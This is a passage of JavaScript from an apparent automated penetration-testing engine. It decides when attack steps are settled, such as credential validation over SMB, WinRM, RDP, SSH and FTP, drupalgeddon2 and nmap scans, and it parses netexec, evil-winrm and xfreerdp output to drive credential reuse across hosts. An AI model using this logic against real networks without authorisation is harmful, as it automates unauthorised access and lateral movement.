        var portOk = !root.OBOL || !root.OBOL.command || !root.OBOL.command.commandPortFeasible
          || root.OBOL.command.commandPortFeasible(cmd, commandFacts).feasible !== false;
        if (portOk && action.eligible(commandFacts) && commandIsEligible(cmd, commandFacts, action)) {
          applicable.push({ cmd: cmd, index: index });
        }
      });
      return applicable;
    }
    var isGuidedSeq = isGuidedSequenceMove(this);
    var allApplicableCompleted = false, someApplicableCompleted = false, someCleanCompleted = false, allRequiredSeqCleanCompleted = false;
    var appList = [];
    if (facts.context && facts.commandCompleted) {
      if (this.id === 'validate-credential' || actionMayMatchCompletedActivity(action, facts)) {
        appList = getApplicable();
        var cleanFn = facts.commandCompletedClean || facts.commandCompleted;
        someApplicableCompleted = appList.some(function (entry) { return facts.commandCompleted(action, entry.cmd, entry.index); });
        if (someApplicableCompleted) {
          someCleanCompleted = cleanFn === facts.commandCompleted ? true : appList.some(function (entry) { return cleanFn(action, entry.cmd, entry.index); });
          allApplicableCompleted = appList.length > 0 && appList.every(function (entry) { return facts.commandCompleted(action, entry.cmd, entry.index); });
          if (isGuidedSeq) {
            var reqSeq = appList.filter(function (entry) { return !(entry.cmd && entry.cmd.alt); });
            if (!reqSeq.length) reqSeq = appList;
            allRequiredSeqCleanCompleted = reqSeq.length > 0 && reqSeq.every(function (entry) { return cleanFn(action, entry.cmd, entry.index); });
          }
        }
      }
    }
    if (this.id === 'validate-credential' && facts.context) {
      var vcTgt = facts.context.target || '';
      var vcPorts = (root.OBOL && root.OBOL.command && root.OBOL.command.openPorts) ? root.OBOL.command.openPorts(facts, vcTgt) : [];
      var vcEngForProtos = facts._resolvedContext && facts._resolvedContext.engagement;
      var vcManualSelId = (vcEngForProtos && vcTgt && root.OBOL && root.OBOL.context && typeof root.OBOL.context.manualSelectedId === 'function')
        ? root.OBOL.context.manualSelectedId(vcEngForProtos, vcTgt)
        : '';
      var latfpOffVc = isLatfpDisabled(facts);
      var vcHostOwnedInScope = !!(allScoped && allScoped.some(function (hf) {
        if (!hf || hf.state !== 'supported') return false;
        if (vcTgt && hf.scope && hf.scope.indexOf('host:') === 0 && hf.scope !== 'host:target' && hf.scope !== ('host:' + vcTgt)) return false;
        if (/^(?:objective\.root_flag|host\.system_flag_sweep_complete|host\.root_flag_sweep_complete|credential\.admin|access\.(?:system|root))$/.test(hf.kind || '')) return true;
        if (hf.kind === 'access.admin') {
          var hv = hf.value || {};
          return !((!latfpOffVc && hv.uac_filtered === true) || /rdp/i.test(String(hv.service || hv.method || '')));
        }
        return false;
      }));
      if (!facts._checkingCredPool && facts.context.selectionSource !== 'explicit' && !vcManualSelId && vcHostOwnedInScope) {
        return true;
      }
      var vcHostInfo = vcHostMeta(facts);
      var hasExecutableAdmin = facts.has('access.system') || facts.has('access.root')
        || (facts.has('access.admin') && !isUacFilteredAdmin(facts));
      function hasUntestedOpenProtocolForCred(credObj, checkOpts) {
        if (hasExecutableAdmin || !vcPorts || !vcPorts.length) return false;
        var credEq = vcCredEquiv(credObj, facts);
        if (!credEq.uBare) return false;
        var openProtos = [];
        var hasSmbP = vcPorts.indexOf(445) >= 0 || vcPorts.indexOf(139) >= 0;
        if (hasSmbP) openProtos.push('smb');
        else if (vcPorts.indexOf(135) >= 0) openProtos.push('wmi');
        if (vcPorts.indexOf(5985) >= 0 || vcPorts.indexOf(5986) >= 0) openProtos.push('winrm');
        if (vcPorts.indexOf(3389) >= 0) openProtos.push('rdp');
        var hasSshP = vcPorts.indexOf(22) >= 0 || vcPorts.indexOf(2222) >= 0
          || (Array.isArray(facts.facts) && facts.facts.some(function (pf) {
            return pf && pf.state === 'supported' && /^port:\d+$/.test(pf.kind || '') && pf.value && /^ssh/i.test(String(pf.value.service || ''));
          }));
        if (hasSshP && credEq.hasPw) openProtos.push('ssh');
        if (vcPorts.indexOf(1433) >= 0) openProtos.push('mssql');
        if (vcPorts.indexOf(21) >= 0 && credEq.hasPw) openProtos.push('ftp');
        if (!openProtos.length) return false;
        var testedProtos = Object.create(null);
        var authedProtos = Object.create(null);
        var hasCredFoothold = false;
        var hasCredExecAdmin = false;
        var factPool = (Array.isArray(facts.facts) ? facts.facts : []).concat(Array.isArray(allScoped) ? allScoped : []);
        var tgtScopeStr = vcTgt ? ('host:' + vcTgt) : '';
        for (var pfi = 0; pfi < factPool.length; pfi++) {
          var pf = factPool[pfi];
          if (!pf || (tgtScopeStr && pf.scope && pf.scope.indexOf('host:') === 0 && pf.scope !== 'host:target' && pf.scope !== tgtScopeStr)) continue;
          if (!vcFactMatchesCred(pf, credEq, vcHostInfo, true)) continue;
          var pfk = String(pf.kind || '');
          var pfv = pf.value || {};
          if (pf.state === 'supported') {
            if (/^foothold\.(?:windows|linux)$/.test(pfk)) {
              hasCredFoothold = true;
            } else if (/^access\.(?:system|root)$/.test(pfk) || (pfk === 'access.admin' && !(pfv && ((!latfpOffVc && pfv.uac_filtered === true) || /rdp/i.test(String(pfv.service || pfv.method || '')))))) {
              hasCredExecAdmin = true;
            }
            if (/^(smb|winrm|rdp|ssh|ftp|mssql|wmi|ldap)\.authenticated$/.test(pfk)) {
              var authP = pfk.split('.')[0];
              testedProtos[authP] = 1;
              authedProtos[authP] = 1;
            } else if (pfk === 'credential.validated' && pfv.service) {
              var valP = String(pfv.service).toLowerCase();
              testedProtos[valP] = 1;
              authedProtos[valP] = 1;
            } else if (pfk === 'db.session' && /mssql/i.test(String(pfv.engine || pfv.service || ''))) {
              testedProtos.mssql = 1;
              authedProtos.mssql = 1;
            } else if (/^(?:credential\.authorization|blocker\.(?:logon_failure|account_disabled|account_locked|password_expired|account_restricted))$/.test(pfk) && pfv.service) {
              testedProtos[String(pfv.service).toLowerCase()] = 1;
            }
          } else if (pf.state === 'refuted' && pfk === 'credential.validation' && pfv.service) {
            testedProtos[String(pfv.service).toLowerCase()] = 1;
          }
        }
        var sawCredEnvError = false;
        if (vcEngForProtos && Array.isArray(vcEngForProtos.activities)) {
          for (var pai = 0; pai < vcEngForProtos.activities.length; pai++) {
            var pact = vcEngForProtos.activities[pai];
            if (!pact) continue;
            var patgt = pact.target || (/^host:/.test(pact.scope || '') ? pact.scope.slice(5) : '');
            var pcmd = String(pact.command || pact.dispatch || '');
            var pcmdLow = pcmd.toLowerCase();
            var pout = String(pact.output || pact.stdout || '');
            var poutLow = pout.toLowerCase();
            if (vcTgt && patgt !== vcTgt && pcmdLow.indexOf(vcTgt.toLowerCase()) < 0 && pout.indexOf(vcTgt) < 0) continue;
            if (pcmdLow.indexOf(credEq.uBare) < 0 && poutLow.indexOf(credEq.uBare) < 0) continue;
            if (credEq.equivTokens.length && !credEq.equivTokens.some(function (t) { return pcmdLow.indexOf(t) >= 0 || poutLow.indexOf(t) >= 0; })) continue;
            var isLocPact = /(?:^|\s)--local-auth\b/i.test(pcmdLow);
            if (credEq.isExplicitDomain && isLocPact) continue;
            if (credEq.isExplicitLocal && !vcHostInfo.hostIsDc && !isLocPact && /\b(?:nxc|netexec|crackmapexec|cme)\s+(?:smb|mssql)\b/i.test(pcmdLow)) continue;
            var pok = (pact.outcome && pact.outcome.kind) || pact.outcomeKind || '';
            if (pok === 'environment-error' || pok === 'parser-error') {
              sawCredEnvError = true;
              continue;
            }
            var nxcSegs = pcmd.match(/\b(?:nxc|netexec|crackmapexec|cme)\s+(smb|winrm|rdp|ssh|ftp|mssql|wmi|ldap)\b/gi) || [];
            if (nxcSegs.length === 1 && !/\bevil-winrm|\bxfreerdp3?|\bssh\b/i.test(pcmd)) {
              var spM = /\b(?:nxc|netexec|crackmapexec|cme)\s+(smb|winrm|rdp|ssh|ftp|mssql|wmi|ldap)\b/i.exec(nxcSegs[0]);
              if (spM) testedProtos[spM[1].toLowerCase()] = 1;
            } else if (nxcSegs.length > 1) {
              var pParts = pcmd.split(/\s*(?:;|&&|\r?\n)\s*/);
              var tgtLowVc = String(vcTgt || '').toLowerCase();
              pParts.forEach(function (seg) {
                var sgLow = seg.toLowerCase();
                var pm = /\b(?:nxc|netexec|crackmapexec|cme)\s+(smb|winrm|rdp|ssh|ftp|mssql|wmi|ldap)\b/i.exec(sgLow);
                if (!pm) return;
                var segSvc = pm[1].toLowerCase();
                if (tgtLowVc && sgLow.indexOf(tgtLowVc) < 0 && /\b\d{1,3}(?:\.\d{1,3}){3}\b/.test(sgLow)) return;
                if (sgLow.indexOf(credEq.uBare) < 0) return;
                if (credEq.equivTokens.length && !credEq.equivTokens.some(function (t) { return sgLow.indexOf(t) >= 0; })) return;
                var segLoc = /(?:^|\s)--local-auth\b/i.test(sgLow);
                if (credEq.isExplicitDomain && segLoc) return;
                if (credEq.isExplicitLocal && !vcHostInfo.hostIsDc && !segLoc && (segSvc === 'smb' || segSvc === 'mssql')) return;
                var outHasProtoForHost = new RegExp('^\\s*' + (segSvc === 'winrm' ? 'WINRM(?:-SSL)?' : (segSvc === 'ldap' ? 'LDAPS?' : segSvc.toUpperCase())) + '\\s+' + (vcTgt ? vcTgt.replace(/\./g, '\\.') : '\\S+') + '\\b', 'im').test(pout);
                if (outHasProtoForHost || pok === 'rejected' || pok === 'authorization-denied' || pok === 'completed-negative') {
                  testedProtos[segSvc] = 1;
                }
              });
              if (vcTgt) {
                var rowResRe = new RegExp('^\\s*(SMB|WINRM(?:-SSL)?|LDAPS?|RDP|SSH|FTP|MSSQL|WMI)\\s+' + vcTgt.replace(/\./g, '\\.') + '\\s+\\d+\\s+\\S+\\s+\\[([+-])\\]\\s+([^\\r\\n]+)$', 'gim');
                var rrm;
                var escU0 = credEq.uBare.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
                var rowUserMatchRe = new RegExp('(?:^|\\\\|\\b|\')' + escU0 + '(?:[:\'\\s]|$)', 'i');
                while ((rrm = rowResRe.exec(pout)) !== null) {
                  if (!rowUserMatchRe.test(rrm[3] || '')) continue;
                  var rSvc = rrm[1].toLowerCase().replace(/-ssl$/, '');
                  if (rSvc === 'ldaps') rSvc = 'ldap';
                  testedProtos[rSvc] = 1;
                }
              }
            } else {
              if (/^\s*SMB\s+/im.test(pout)) testedProtos.smb = 1;
              if (/^\s*WINRM(?:-SSL)?\s+/im.test(pout) || /\bevil-winrm\b/i.test(pcmd)) testedProtos.winrm = 1;
              if (/^\s*RDP\s+/im.test(pout) || /\bxfreerdp3?\b/i.test(pcmd)) testedProtos.rdp = 1;
              if (/^\s*SSH\s+/im.test(pout)) testedProtos.ssh = 1;
              if (/^\s*FTP\s+/im.test(pout)) testedProtos.ftp = 1;
              if (/^\s*MSSQL\s+/im.test(pout)) testedProtos.mssql = 1;
              if (/^\s*WMI\s+/im.test(pout)) testedProtos.wmi = 1;
              if (/^\s*LDAPS?\s+/im.test(pout)) testedProtos.ldap = 1;
            }
          }
        }
        if (checkOpts && checkOpts.requireEnvError && !sawCredEnvError) return false;
        if (hasCredExecAdmin || hasCredFoothold || authedProtos.ssh || authedProtos.rdp) return false;
        if (facts.has('web.authenticated') && facts.has('vuln.vestacp')) return false;
        var panelProfs = valsOf('web.panel_profile');
        panelProfs.forEach(function (pp) {
          if (!pp) return;
          if (pp.ssh_tested) testedProtos.ssh = 1;
          if (pp.ftp_tested) testedProtos.ftp = 1;
        });
        if (authedProtos.winrm && (!isUacFilteredAdmin(facts) || vcPorts.indexOf(3389) < 0 || testedProtos.rdp)) return false;
        return openProtos.some(function (pr) {
          if (pr === 'ftp' && (authedProtos.winrm || authedProtos.rdp)) return false;
          return !testedProtos[pr];
        });
      }
      var curCredEq = vcCredEquiv(null, facts);
      var isAlreadyAuth = facts.has('credential.validated') || facts.has('smb.authenticated')
        || facts.has('winrm.authenticated') || facts.has('ldap.authenticated')
        || facts.has('ssh.authenticated') || facts.has('rdp.authenticated') || facts.has('mssql.authenticated');
      var vcFactPool = (Array.isArray(facts.facts) ? facts.facts : []).concat(Array.isArray(allScoped) ? allScoped : []);
      var vcTgtScopeStr = vcTgt ? ('host:' + vcTgt) : '';
      if (facts._checkingCredPool) {
        isAlreadyAuth = vcFactPool.some(function (f) {
          if (!f || f.state !== 'supported') return false;
          if (vcTgtScopeStr && f.scope && f.scope.indexOf('host:') === 0 && f.scope !== 'host:target' && f.scope !== vcTgtScopeStr) return false;
          if (!/^(?:credential\.validated|(?:smb|winrm|ldap|ssh|rdp|mssql)\.authenticated)$/.test(f.kind)) return false;
          return vcFactMatchesCred(f, curCredEq, vcHostInfo, true);
        });
      }
      var hasLocalRejection = false, hasDomainRejection = false;
      for (var rfi = 0; rfi < vcFactPool.length; rfi++) {
        var rf = vcFactPool[rfi];
        if (!rf || (vcTgtScopeStr && rf.scope && rf.scope.indexOf('host:') === 0 && rf.scope !== 'host:target' && rf.scope !== vcTgtScopeStr)) continue;
        var isRejFact = (rf.state === 'refuted' && rf.kind === 'credential.validation')
          || (rf.state === 'supported' && /^blocker\.(?:logon_failure|account_disabled|account_locked|password_expired)$/.test(rf.kind));
        if (!isRejFact) continue;
        if (!vcFactMatchesCred(rf, curCredEq, vcHostInfo, true)) continue;
        var rfDom = String((rf.value && rf.value.domain) || '').trim().toLowerCase().replace(/\.$/, '');
        var rfIsLocal = !!(rfDom && (rfDom === '.' || vcHostInfo.aliases[rfDom] || (rfDom.indexOf('.') < 0 && (!vcHostInfo.targetDom || rfDom !== vcHostInfo.targetDom.split('.')[0]))));
        if (rfIsLocal) hasLocalRejection = true;
        else hasDomainRejection = true;
      }
      if (vcEngForProtos && Array.isArray(vcEngForProtos.activities) && curCredEq.uBare) {
        for (var rai0 = 0; rai0 < vcEngForProtos.activities.length; rai0++) {
          var ract0 = vcEngForProtos.activities[rai0];
          if (!ract0) continue;
          var rTgt0 = ract0.target || (/^host:/.test(ract0.scope || '') ? ract0.scope.slice(5) : '');
          var rCmd0 = String(ract0.command || ract0.dispatch || '');
          var rCmdLow0 = rCmd0.toLowerCase();
          var rOut0 = String(ract0.output || ract0.stdout || '');
          var rOutLow0 = rOut0.toLowerCase();
          if (vcTgt && rTgt0 !== vcTgt && rCmdLow0.indexOf(vcTgt.toLowerCase()) < 0 && rOut0.indexOf(vcTgt) < 0) continue;
          if (rCmdLow0.indexOf(curCredEq.uBare) < 0 && rOutLow0.indexOf(curCredEq.uBare) < 0) continue;
          if (curCredEq.equivTokens.length && !curCredEq.equivTokens.some(function (t) { return rCmdLow0.indexOf(t) >= 0 || rOutLow0.indexOf(t) >= 0; })) continue;
          var rok0 = (ract0.outcome && ract0.outcome.kind) || ract0.outcomeKind || '';
          if (rok0 === 'rejected' || rok0 === 'authorization-denied' || (rok0 === 'completed-negative' && (ract0.action_id || ract0.actionId) === 'validate-credential')) {
            var rSegs0 = (/[;\n]|&&/.test(rCmdLow0) && curCredEq.uBare)
              ? rCmdLow0.split(/\s*(?:;|&&|\r?\n)\s*/).filter(function (sg) {
                  return sg && sg.indexOf(curCredEq.uBare) >= 0 && (!vcTgt || sg.indexOf(vcTgt.toLowerCase()) >= 0 || !/\b\d{1,3}(?:\.\d{1,3}){3}\b/.test(sg));
                })
              : [rCmdLow0];
            if (!rSegs0.length) rSegs0 = [rCmdLow0];
            rSegs0.forEach(function (sg) {
              if (/(?:^|\s)--local-auth\b/i.test(sg)) hasLocalRejection = true;
              else hasDomainRejection = true;
            });
          }
        }
      }
      var isRejectedCred = false;
      if (curCredEq.isExplicitLocal && !vcHostInfo.hostIsDc) {
        isRejectedCred = hasLocalRejection;
      } else if (curCredEq.isExplicitDomain || vcHostInfo.hostIsDc) {
        isRejectedCred = hasDomainRejection;
      } else {
        var needsFallbackLocal = appList.some(function (entry) {
          return entry.cmd && (entry.cmd.local_auth_fallback || entry.cmd.variant === 'local_auth_fallback')
            && (!facts.commandCompleted || !facts.commandCompleted(action, entry.cmd, entry.index))
            && !hasLocalRejection;
        });
        isRejectedCred = (hasDomainRejection || hasLocalRejection) && !needsFallbackLocal;
      }
      function isSkippedPoolUser(u) {
        var ub = String(u || '').trim().replace(/^.*\\/, '').split('@')[0].toLowerCase();
        return !ub || /\$$/.test(ub) || /^(?:guest|defaultaccount|krbtgt|wdagutilityaccount|dpapi_machinekey|dpapi_userkey|nl\$km|keepass_master|cloudbase-init)$/.test(ub);
      }
      var isSkippedActiveCred = !!(facts._resolvedContext && facts._resolvedContext.credential && !vcManualSelId && isSkippedPoolUser(curCredEq.uBare));
      if (!isAlreadyAuth && !isSkippedActiveCred && vcPorts && vcPorts.length > 0 && hasUntestedOpenProtocolForCred(facts._resolvedContext && facts._resolvedContext.credential, { requireEnvError: true })) {
        return false;
      }
      if (isSkippedActiveCred) isRejectedCred = true;
      if (facts._checkingCredPool && isRejectedCred) {
        return true;
      }
      var hasHostFoothold0 = facts.has('foothold.linux') || facts.has('foothold.windows');
      var vcCurCred = facts._resolvedContext && facts._resolvedContext.credential;
      var vcCurForLow = vcCurCred && vcCurCred.forHost ? String(vcCurCred.forHost).toLowerCase() : '';
      var vcCurHostBound = !!(vcCurCred && (
        vcCurCred.originHost === vcTgt
        || (vcCurCred.scope === ('host:' + vcTgt) && !vcCurCred.unvalidatedOnTarget)
        || (vcCurForLow && vcHostInfo.aliases && (vcHostInfo.aliases[vcCurForLow] || vcHostInfo.aliases[vcCurForLow.split('.')[0]]))
      ));
      var skipCrossHostPostFoothold = !!(hasHostFoothold0 && !hasExecutableAdmin && !facts._checkingCredPool && !vcManualSelId
        && facts.context.selectionSource === 'cross-host-reuse' && !vcCurHostBound);
      if ((isAlreadyAuth || skipCrossHostPostFoothold) && vcPorts && vcPorts.length > 0) {
        if (isAlreadyAuth && !hasExecutableAdmin && hasUntestedOpenProtocolForCred(facts._resolvedContext && facts._resolvedContext.credential)) {
          return false;
        }
        if (!facts._checkingCredPool && !hasExecutableAdmin && !(facts.has('ssh.authenticated') && !hasHostFoothold0) && allScoped && root.OBOL && root.OBOL.context && root.OBOL.context.resolve) {
          var vcFrame0 = facts._resolvedContext && facts._resolvedContext._frame;
          if (vcFrame0 && vcFrame0._vcPoolAuthSettled !== undefined) return vcFrame0._vcPoolAuthSettled;
          var vcEng0 = facts._resolvedContext && facts._resolvedContext.engagement;
          var curCredId0 = facts.context.credentialId;
          var seenCandIds0 = Object.create(null);
          if (curCredId0) seenCandIds0[curCredId0] = 1;
          var firstFhIdx0 = -1;
          if (hasHostFoothold0) {
            for (var fhi0 = 0; fhi0 < allScoped.length; fhi0++) {
              var fhf0 = allScoped[fhi0];
              if (fhf0 && fhf0.state === 'supported' && fhf0.scope === ('host:' + vcTgt) && /^(?:foothold\.(?:linux|windows)|(?:ssh|winrm|smb)\.authenticated)$/.test(fhf0.kind)) {
                firstFhIdx0 = fhi0;
                break;
              }
            }
          }
          for (var cfi0 = (firstFhIdx0 >= 0 ? firstFhIdx0 + 1 : 0); cfi0 < allScoped.length; cfi0++) {
            var cf0 = allScoped[cfi0];
            if (!cf0 || cf0.state !== 'supported' || (cf0.kind !== 'credential.available' && cf0.kind !== 'credential.reuse_candidate') || !cf0.value || cf0.value.speculativeCrossDomainReuse || cf0.value.vaultUnlockOnly || cf0.value.secret_purpose === 'vault_unlock' || cf0.value.kind === 'keepass_master' || cf0.value.method === 'keepass' || cf0.value.hash_type === 'archive' || (!cf0.value.password && !cf0.value.nthash && !cf0.value.hash)) continue;
            if (hasHostFoothold0 && ((cf0.scope !== ('host:' + vcTgt) && cf0.value.originHost !== vcTgt) || cf0.source === 'cross-host-reuse' || cf0.value.unvalidatedOnTarget)) continue;
            if (facts.has('foothold.linux') && String(cf0.value.user || cf0.value.username || '').toLowerCase() !== 'root') {
              var cf0Method = String(cf0.value.method || cf0.value.via || '');
              if (cf0.value.discoveredPostFoothold || /^(?:config-|cms-|[a-z0-9_-]+-config$|mysqli-|jdbc-|su$|john$|hashcat$)/i.test(cf0Method) || cf0.source === 'crack-archive' || cf0.source === 'linux-user-switch') continue;
            }
            if (isSkippedPoolUser(cf0.value.user || cf0.value.username)) continue;
            if (String(cf0.value.user || '').toLowerCase() === 'admin' && cf0.value.password === 'admin') continue;
            var candMat0 = (vcFrame0 && vcFrame0.materials && vcFrame0.materials.has(cf0))
              ? vcFrame0.materials.get(cf0)
              : (root.OBOL.context.material ? root.OBOL.context.material(cf0.value, cf0.scope) : null);
            var candId0 = (candMat0 && candMat0.id) || cf0.value.credentialId;
            if (!candId0 || seenCandIds0[candId0]) continue;
            seenCandIds0[candId0] = 1;
            var candResolved0 = root.OBOL.context.resolve({ engagement: vcEng0, target: vcTgt, credentialId: candId0, actionId: 'validate-credential', _frame: vcFrame0 });
            if (candResolved0 && candResolved0.facts) {
              candResolved0.facts._checkingCredPool = true;
              var candSettled0 = action.settled(candResolved0.facts);
              delete candResolved0.facts._checkingCredPool;
              if (!candSettled0) {
                if (vcFrame0) vcFrame0._vcPoolAuthSettled = false;
                return false;
              }
            }
          }
          if (vcFrame0) vcFrame0._vcPoolAuthSettled = true;
        }
        return true;
      }
      if (!isRejectedCred && appList.length > 0 && !allApplicableCompleted) return false;
      if (appList.length === 0 && (!vcPorts || vcPorts.length === 0)) return false;
      if (!facts._checkingCredPool && (facts.context.selectionSource === 'cross-host-reuse' || isRejectedCred) && allScoped && root.OBOL && root.OBOL.context && root.OBOL.context.resolve) {
        var vcFrame = facts._resolvedContext && facts._resolvedContext._frame;
        if (vcFrame && vcFrame._vcPoolReuseSettled !== undefined) return vcFrame._vcPoolReuseSettled;
        var vcEng = facts._resolvedContext && facts._resolvedContext.engagement;
        var curCredId = facts.context.credentialId;
        var seenCandIds = Object.create(null);
        if (curCredId) seenCandIds[curCredId] = 1;
        for (var cfi = 0; cfi < allScoped.length; cfi++) {
          var cf = allScoped[cfi];
          if (!cf || cf.state !== 'supported' || (cf.kind !== 'credential.available' && cf.kind !== 'credential.reuse_candidate') || !cf.value || cf.value.speculativeCrossDomainReuse || cf.value.vaultUnlockOnly || cf.value.secret_purpose === 'vault_unlock' || cf.value.kind === 'keepass_master' || cf.value.method === 'keepass' || cf.value.hash_type === 'archive' || (!cf.value.password && !cf.value.nthash && !cf.value.hash)) continue;
          if (isSkippedPoolUser(cf.value.user || cf.value.username)) continue;
          var candMat = (vcFrame && vcFrame.materials && vcFrame.materials.has(cf))
            ? vcFrame.materials.get(cf)
            : (root.OBOL.context.material ? root.OBOL.context.material(cf.value, cf.scope) : null);
          var candId = (candMat && candMat.id) || cf.value.credentialId;
          if (!candId || seenCandIds[candId]) continue;
          seenCandIds[candId] = 1;
          var candResolved = root.OBOL.context.resolve({ engagement: vcEng, target: vcTgt, credentialId: candId, actionId: 'validate-credential', _frame: vcFrame });
          if (candResolved && candResolved.facts) {
            candResolved.facts._checkingCredPool = true;
            var candSettled = action.settled(candResolved.facts);
            delete candResolved.facts._checkingCredPool;
            if (!candSettled) {
              if (vcFrame) vcFrame._vcPoolReuseSettled = false;
              return false;
            }
          }
        }
        if (vcFrame) vcFrame._vcPoolReuseSettled = true;
      }
      return true;
    }
    if (this.id === 'validate-web-panel') {
      var wpHave = canUseFastHave(facts, preHave) ? preHave : augmentProjectedKinds(facts, facts.kinds());
      if (wpHave['web.authenticated'] || wpHave['foothold.linux'] || wpHave['access.root'] || wpHave['access.admin'] || wpHave['access.system'] || wpHave['objective.root_flag']) {
        return true;
      }
      var wpProfs = valsOf('web.panel_profile');
      if (wpProfs.some(function (pp) { return pp && (pp.authenticated === true || pp.all_rejected === true || pp.checked === true) && !wpHave['blocker.rate_limited']; })) {
        return true;
      }
      return false;
    }
    if (this.id === 'content-discovery' && root.OBOL && root.OBOL.command && root.OBOL.command.webOrigins) {
      var cdTgt = (facts.context && facts.context.target) || '';
      var cdEng = facts._resolvedContext && facts._resolvedContext.engagement;
      var woInfo = root.OBOL.command.webOrigins(facts, { target: cdTgt, engagement: cdEng });
      if (woInfo && woInfo.all && woInfo.all.length > 0) {
        return woInfo.unmapped.length === 0;
      }
    }
    if (this.id === 'drupalgeddon2') return !!(facts.has('foothold.linux') || (facts.has('foothold.windows') && !facts.has('vuln.drupalgeddon2')));
    if (this.id === 'nmap-version-scripts') {
      if (getDegradedNmapState(facts).degraded) return false;
      var fastVerHave = canUseFastHave(facts, preHave) ? preHave : augmentProjectedKinds(facts, facts.kinds());
      if (fastVerHave['scan.nmap.version'] || fastVerHave['service.version']) return true;
    }
    if (this.id === 'nmap-vuln-scripts') {
      var fastNseHave = canUseFastHave(facts, preHave) ? preHave : augmentProjectedKinds(facts, facts.kinds());
      return !!(fastNseHave['scan.nmap.vuln'] || (fastNseHave['scan.nmap.nse'] && !fastNseHave['smb.smbv1'])) || allApplicableCompleted;
    }
    if (this.id === 'recon-snmp') {
      var snmpInfos = (facts && typeof facts.values === 'function') ? (facts.values('snmp.info') || []) : [];
      var snmpWalked = snmpInfos.some(function (v) { return v && v.walked; });
      if (snmpWalked || allApplicableCompleted) return true;
    }
    if (this.id === 'recon-ftp') {
      var fastFtpHave = canUseFastHave(facts, preHave) ? preHave : augmentProjectedKinds(facts, facts.kinds());
      var hasAnonMirror = !!(fastFtpHave['ftp.anonymous_login'] && valsOf('loot.files').some(function (lf) {
        return lf && /^(?:ftp-download|ftp-mirror)$/i.test(String(lf.via || ''));
      }));
      var hasAuthFtpDone = !!(fastFtpHave['ftp.authenticated'] && (fastFtpHave['loot.files'] || fastFtpHave['ftp.files'] || fastFtpHave['ftp.anon_write']));
      if (hasAnonMirror || hasAuthFtpDone) {
        var ftpFactList = allScoped || (Array.isArray(facts && facts.facts) ? facts.facts : []);
        var lastAuthIdx = -1, lastAuthSrc = '', lastMirrorIdx = -1, lastMirrorSrc = '';
        var refutedFtpKeys = Object.create(null);
        var ftpAuthUsers = Object.create(null);
        for (var ffi = 0; ffi < ftpFactList.length; ffi++) {
          var ff = ftpFactList[ffi];
          if (!ff || !ff.value) continue;
          var ffv = ff.value;
          if (ff.state === 'refuted' && ff.kind === 'credential.validation' && String(ffv.service || '').toLowerCase() === 'ftp') {
            var rfu = String(ffv.user || ffv.username || '').trim().toLowerCase();
            if (rfu) refutedFtpKeys[rfu] = ffi;
            continue;
          }
          if (ff.state !== 'supported') continue;
          if (ff.kind === 'ftp.authenticated' || (ff.kind === 'credential.validated' && String(ffv.service || '').toLowerCase() === 'ftp' && ffv.outcome === 'accepted')) {
            var ffu = String(ffv.user || ffv.username || '').trim().toLowerCase();
            if (ffu && ffu !== 'anonymous' && ffu !== 'ftp') {
              ftpAuthUsers[ffu] = ffi;
              if (ffi > lastAuthIdx) { lastAuthIdx = ffi; lastAuthSrc = String(ff.source || ''); }
            }
          } else if ((ff.kind === 'loot.files' && /^(?:ftp-download|ftp-mirror|ftp-client)$/i.test(String(ffv.via || ''))) || ff.kind === 'ftp.files') {
            if (!/nmap-ftp/i.test(String(ffv.tool || ''))) { lastMirrorIdx = ffi; lastMirrorSrc = String(ff.source || ''); }
          }
        }
        var hasUnmirroredNonAnonFtp = !!(lastAuthIdx >= 0 && lastMirrorIdx < lastAuthIdx && (!lastAuthSrc || lastAuthSrc !== lastMirrorSrc));
        if (!hasUnmirroredNonAnonFtp) {
          for (var fci = 0; fci < ftpFactList.length; fci++) {
            var fcf = ftpFactList[fci];
            if (!fcf || fcf.state !== 'supported' || !fcf.value) continue;
            if (fcf.kind !== 'credential.available' && fcf.kind !== 'credential.plaintext') continue;
            var fcv = fcf.value;
            var fcu = String(fcv.user || fcv.username || '').trim().toLowerCase();
            var fcp = String(fcv.password || fcv.secret || '').trim();
            if (!fcu || !fcp || fcu === 'anonymous' || fcu === 'ftp') continue;
            if (/^(?:exiftool-same-as-user|same-as-user)$/i.test(String(fcv.via || fcv.method || ''))) continue;
            if (fcv.unvalidatedOnTarget || fcv.speculativeCrossDomainReuse) continue;
            if (refutedFtpKeys[fcu] != null && refutedFtpKeys[fcu] >= fci) continue;
            var credSvc = String(fcv.service || '').toLowerCase();
            if (credSvc && credSvc !== 'ftp') continue;
            if (!credSvc && !/ftp/i.test(String(fcv.via || fcv.method || ''))) continue;
            if (ftpAuthUsers[fcu] != null && (lastMirrorIdx >= ftpAuthUsers[fcu] || (lastAuthSrc && lastAuthSrc === lastMirrorSrc))) continue;
            var ftpEng = (facts._resolvedContext && facts._resolvedContext.engagement) || (root.OBOL && root.OBOL.store && typeof root.OBOL.store.active === 'function' ? root.OBOL.store.active() : null);
            var ftpTgt = (facts.context && facts.context.target) || (facts._resolvedContext && facts._resolvedContext.target) || (/^host:(.+)$/.exec(fcf.scope || '') || ['', ''])[1] || '';
            var mirroredAfterCred = lastMirrorIdx > fci;
            var triedFtpWithUser = mirroredAfterCred || !!(ftpEng && Array.isArray(ftpEng.activities) && ftpEng.activities.some(function (act) {
              if (!act) return false;
              var aTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
              if (ftpTgt && aTgt && aTgt !== ftpTgt) return false;
              var ac = String(act.command || act.dispatch || '').toLowerCase();
              return ((act.action_id || act.actionId) === 'recon-ftp' || /\b(?:wget|l?ftp|nxc\s+ftp|curl\s+ftp:)\b/i.test(ac)) && ac.indexOf(fcu) >= 0;
            }));
            if (!triedFtpWithUser) { hasUnmirroredNonAnonFtp = true; break; }
          }
        }
        if (!hasUnmirroredNonAnonFtp) return true;
        return false;
      }
    }
    if (this.id === 'nmap-fast-open-ports') {
      var degQuickCheck = getDegradedNmapState(facts);
      if (degQuickCheck.degraded && !degQuickCheck.quickRecovered) return false;
      if (allApplicableCompleted) {
        var fastOpenHave = canUseFastHave(facts, preHave) ? preHave : augmentProjectedKinds(facts, facts.kinds());
        if ((fastOpenHave['pivot.active'] || fastOpenHave['tunnel.route'] || fastOpenHave['tunnel.socks']) && !fastOpenHave['ports.open'] && !fastOpenHave['scan.nmap.quick']) {
          allApplicableCompleted = false;
        }
      }
    }
